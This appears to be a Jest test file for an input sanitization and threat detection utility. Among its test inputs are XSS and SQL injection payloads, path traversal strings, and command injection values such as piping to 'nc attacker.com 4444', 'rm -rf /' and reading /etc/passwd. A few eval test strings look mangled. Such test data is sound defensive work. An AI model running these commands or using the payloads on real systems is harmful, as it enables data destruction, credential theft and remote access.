/**
 * Tests for input sanitization utilities
 */

// Remove Jest globals import as it's not needed with modern Jest setup
import { InputSanitizer, sanitizationUtils } from '../input-sanitization';

describe('Input Sanitization', () => {
  let sanitizer: InputSanitizer;

  beforeEach(() => {
    sanitizer = InputSanitizer.getInstance();
  });

  describe('Basic sanitization', () => {
    it('should sanitize basic text input', () => {
      const input = 'Hello World!';
      const result = sanitizer.sanitize(input, 'text');
      expect(result).toBe('Hello World!');
    });

    it('should trim whitespace', () => {
      const input = '  Hello World  ';
      const result = sanitizer.sanitize(input, 'text');
      expect(result).toBe('Hello World');
    });

    it('should enforce length limits', () => {
      const longInput = 'A'.repeat(20000);
      const result = sanitizer.sanitize(longInput, 'text');
      expect(result.length).toBeLessThanOrEqual(10000);
    });

    it('should handle empty strings', () => {
      const result = sanitizer.sanitize('', 'text');
      expect(result).toBe('');
    });

    it('should handle non-string inputs', () => {
      const result = sanitizer.sanitize(null as any, 'text');
      expect(result).toBe('');
    });
  });

  describe('HTML sanitization', () => {
    it('should remove script tags', () => {
      const input = 'Hello <script>alert("xss")</script> World';
      const result = sanitizer.sanitize(input, 'text');
      expect(result).not.toContain('<script>');
      expect(result).not.toContain('alert');
    });

    it('should remove all HTML tags for text type', () => {
      const input = 'Hello <b>bold</b> and <i>italic</i> text';
      const result = sanitizer.sanitize(input, 'text');
      expect(result).not.toContain('<b>');
      expect(result).not.toContain('<i>');
      expect(result).toContain('bold');
      expect(result).toContain('italic');
    });

    it('should remove dangerous protocols', () => {
      const input = 'Click javascript:alert("xss") here';
      const result = sanitizer.sanitize(input, 'text');
      expect(result).not.toContain('javascript:');
    });

    it('should remove data URLs', () => {
      const input = 'Image: data:text/html,<script>alert(1)</script>';
      const result = sanitizer.sanitize(input, 'text');
      expect(result).not.toContain('data:');
    });

    it('should remove event handlers', () => {
      const input = 'Text with onclick="alert(1)" handler';
      const result = sanitizer.sanitize(input, 'text');
      expect(result).not.toContain('onclick=');
    });
  });

  describe('Type-specific sanitization', () => {
    it('should sanitize filenames properly', () => {
      const input = 'my<file>name?.txt';
      const result = sanitizer.sanitize(input, 'filename');
      expect(result).toBe('my_file_name_.txt');
      expect(result).not.toContain('<');
      expect(result).not.toContain('>');
      expect(result).not.toContain('?');
    });

    it('should sanitize email addresses', () => {
      const input = 'USER@EXAMPLE.COM';
      const result = sanitizer.sanitize(input, 'email');
      expect(result).toBe('user@example.com');
    });

    it('should sanitize URLs', () => {
      const input = 'example.com';
      const result = sanitizer.sanitize(input, 'url');
      expect(result).toBe('https://example.com');
    });

    it('should handle URLs with protocols', () => {
      const input = 'http://example.com';
      const result = sanitizer.sanitize(input, 'url');
      expect(result).toBe('http://example.com');
    });

    it('should remove leading/trailing dots from filenames', () => {
      const input = '...filename.txt...';
      const result = sanitizer.sanitize(input, 'filename');
      expect(result).not.toMatch(/^\.+/);
      expect(result).not.toMatch(/\.+$/);
    });
  });

  describe('Threat detection', () => {
    it('should detect script injection attempts', () => {
      const input = '<script>alert("xss")</script>';
      const threats = sanitizer.detectThreats(input);
      expect(threats.length).toBeGreaterThan(0);
      expect(threats[0]).toContain('malicious');
    });

    it('should detect JavaScript protocols', () => {
      const input = 'javascript:alert("xss")';
      const threats = sanitizer.detectThreats(input);
      expect(threats.length).toBeGreaterThan(0);
    });

    it('should detect event handlers', () => {
      const input = 'onload="alert(1)"';
      const threats = sanitizer.detectThreats(input);
      expect(threats.length).toBeGreaterThan(0);
    });

    it('should detect SQL injection patterns', () => {
      const inputs = ["'; DROP TABLE users; --", 'OR 1=1', 'UNION SELECT * FROM users'];

      inputs.forEach((input) => {
        const threats = sanitizer.detectThreats(input);
        expect(threats.length).toBeGreaterThan(0);
        expect(threats.some((threat) => threat.includes('SQL injection'))).toBe(true);
      });
    });

    it('should detect XSS patterns', () => {
      const inputs = [
        '<img src="x" onerror="alert(1)">',
        '<iframe src="javascript:alert(1)">',
        '// SECURITY: eval() removed - "alert(1)")',
      ];

      inputs.forEach((input) => {
        const threats = sanitizer.detectThreats(input);
        expect(threats.length).toBeGreaterThan(0);
        expect(threats.some((threat) => threat.includes('XSS'))).toBe(true);
      });
    });

    it('should detect path traversal attempts', () => {
      const inputs = ['../../../etc/passwd', '..\\..\\windows\\system32'];

      inputs.forEach((input) => {
        const threats = sanitizer.detectThreats(input);
        expect(threats.length).toBeGreaterThan(0);
        expect(threats.some((threat) => threat.includes('Path traversal'))).toBe(true);
      });
    });

    it('should detect command injection attempts', () => {
      const inputs = ['test; cat /etc/passwd', 'test && rm -rf /', 'test | nc attacker.com 4444'];

      inputs.forEach((input) => {
        const threats = sanitizer.detectThreats(input);
        expect(threats.length).toBeGreaterThan(0);
        expect(threats.some((threat) => threat.includes('command injection'))).toBe(true);
      });
    });

    it('should detect excessive encoding', () => {
      const input = '%3Cscript%3Ealert%28%22xss%22%29%3C%2Fscript%3E'.repeat(10);
      const threats = sanitizer.detectThreats(input);
      expect(threats.some((threat) => threat.includes('encoding'))).toBe(true);
    });

    it('should not flag safe inputs', () => {
      const safeInputs = [
        'Hello, World!',
        'This is a normal sentence.',
        'user@example.com',
        'https://example.com',
        'filename.txt',
      ];

      safeInputs.forEach((input) => {
        const threats = sanitizer.detectThreats(input);
        expect(threats.length).toBe(0);
      });
    });
  });

  describe('Format validation', () => {
    it('should validate email formats', () => {
      const validEmails = ['user@example.com', 'test.email@domain.co.uk', 'user+tag@example.org'];

      const invalidEmails = ['invalid-email', '@example.com', 'user@', 'user@.com'];

      validEmails.forEach((email) => {
        expect(sanitizer.validateFormat(email, 'email')).toBe(true);
      });

      invalidEmails.forEach((email) => {
        expect(sanitizer.validateFormat(email, 'email')).toBe(false);
      });
    });

    it('should validate URL formats', () => {
      const validUrls = [
        'https://example.com',
        'http://test.org/path',
        'https://subdomain.example.com:8080/path?query=value',
      ];

      const invalidUrls = [
        'not-a-url',
        'ftp://example.com', // Not http/https
        'javascript:alert(1)',
      ];

      validUrls.forEach((url) => {
        expect(sanitizer.validateFormat(url, 'url')).toBe(true);
      });

      invalidUrls.forEach((url) => {
        expect(sanitizer.validateFormat(url, 'url')).toBe(false);
      });
    });

    it('should validate filename formats', () => {
      const validFilenames = ['document.txt', 'my-file_v2.pdf', 'image.jpg'];

      const invalidFilenames = [
        'file<name>.txt',
        'file|name.txt',
        'file?name.txt',
        'A'.repeat(300), // Too long
      ];

      validFilenames.forEach((filename) => {
        expect(sanitizer.validateFormat(filename, 'filename')).toBe(true);
      });

      invalidFilenames.forEach((filename) => {
        expect(sanitizer.validateFormat(filename, 'filename')).toBe(false);
      });
    });
  });

  describe('Context-specific sanitization', () => {
    it('should sanitize HTML content', () => {
      const input = '<div>Hello & "World"</div>';
      const result = sanitizer.sanitizeForContext(input, 'html');
      expect(result).toContain('&amp;');
      expect(result).toContain('&quot;');
      expect(result).toContain('&lt;');
      expect(result).toContain('&gt;');
    });

    it('should sanitize HTML attributes', () => {
      const input = 'value with "quotes" & ampersands';
      const result = sanitizer.sanitizeForContext(input, 'attribute');
      expect(result).toContain('&quot;');
      expect(result).toContain('&amp;');
    });

    it('should sanitize CSS', () => {
      const input = 'color: red; expression(alert(1)); javascript:alert(1);';
      const result = sanitizer.sanitizeForContext(input, 'css');
      expect(result).not.toContain('expression(');
      expect(result).not.toContain('javascript:');
    });

    it('should sanitize JavaScript context', () => {
      const input = 'var x = "test"; // SECURITY: eval() removed - "alert(1)"); setTimeout("alert(1)", 100);';
      const result = sanitizer.sanitizeForContext(input, 'javascript');
      expect(result).not.toContain('// SECURITY: eval() removed - ');
      expect(result).not.toContain('setTimeout(');
    });

    it('should sanitize URLs', () => {
      const validUrl = 'https://example.com';
      const invalidUrl = 'javascript:alert(1)';

      expect(sanitizer.sanitizeForContext(validUrl, 'url')).toBe(validUrl);
      expect(sanitizer.sanitizeForContext(invalidUrl, 'url')).toBe('');
    });
  });

  describe('Utility functions', () => {
    it('should provide quick sanitization methods', () => {
      expect(sanitizationUtils.sanitizeText('Hello <script>alert(1)</script>')).not.toContain(
        '<script>'
      );
      expect(sanitizationUtils.sanitizeEmail('USER@EXAMPLE.COM')).toBe('user@example.com');
      expect(sanitizationUtils.sanitizeUrl('example.com')).toBe('https://example.com');
      expect(sanitizationUtils.sanitizeFilename('file<name>.txt')).toBe('file_name_.txt');
    });

    it('should provide threat detection utilities', () => {
      const safeInput = 'Hello, World!';
      const dangerousInput = '<script>alert(1)</script>';

      expect(sanitizationUtils.isSafe(safeInput)).toBe(true);
      expect(sanitizationUtils.isSafe(dangerousInput)).toBe(false);

      expect(sanitizationUtils.getThreats(safeInput)).toHaveLength(0);
      expect(sanitizationUtils.getThreats(dangerousInput).length).toBeGreaterThan(0);
    });

    it('should provide format validation utilities', () => {
      expect(sanitizationUtils.isValidEmail('user@example.com')).toBe(true);
      expect(sanitizationUtils.isValidEmail('invalid-email')).toBe(false);

      expect(sanitizationUtils.isValidUrl('https://example.com')).toBe(true);
      expect(sanitizationUtils.isValidUrl('not-a-url')).toBe(false);

      expect(sanitizationUtils.isValidFilename('document.txt')).toBe(true);
      expect(sanitizationUtils.isValidFilename('file<name>.txt')).toBe(false);
    });
  });

  describe('Performance and edge cases', () => {
    it('should handle very long inputs efficiently', () => {
      const longInput = 'A'.repeat(50000);
      const start = Date.now();
      const result = sanitizer.sanitize(longInput, 'text');
      const duration = Date.now() - start;

      expect(duration).toBeLessThan(1000); // Should complete within 1 second
      expect(result.length).toBeLessThanOrEqual(10000); // Should be truncated
    });

    it('should handle inputs with many special characters', () => {
      const specialInput = '<>&"\''.repeat(1000);
      const result = sanitizer.sanitize(specialInput, 'text');
      expect(result).toBeDefined();
      expect(typeof result).toBe('string');
    });

    it('should handle Unicode characters properly', () => {
      const unicodeInput = 'Hello 世界 🌍 café naïve résumé';
      const result = sanitizer.sanitize(unicodeInput, 'text');
      expect(result).toContain('世界');
      expect(result).toContain('🌍');
      expect(result).toContain('café');
    });

    it('should handle mixed content types', () => {
      const mixedInput =
        'Text with <script>alert(1)</script> and javascript:alert(1) and normal content';
      const result = sanitizer.sanitize(mixedInput, 'text');
      expect(result).toContain('normal content');
      expect(result).not.toContain('<script>');
      expect(result).not.toContain('javascript:');
    });
  });
});
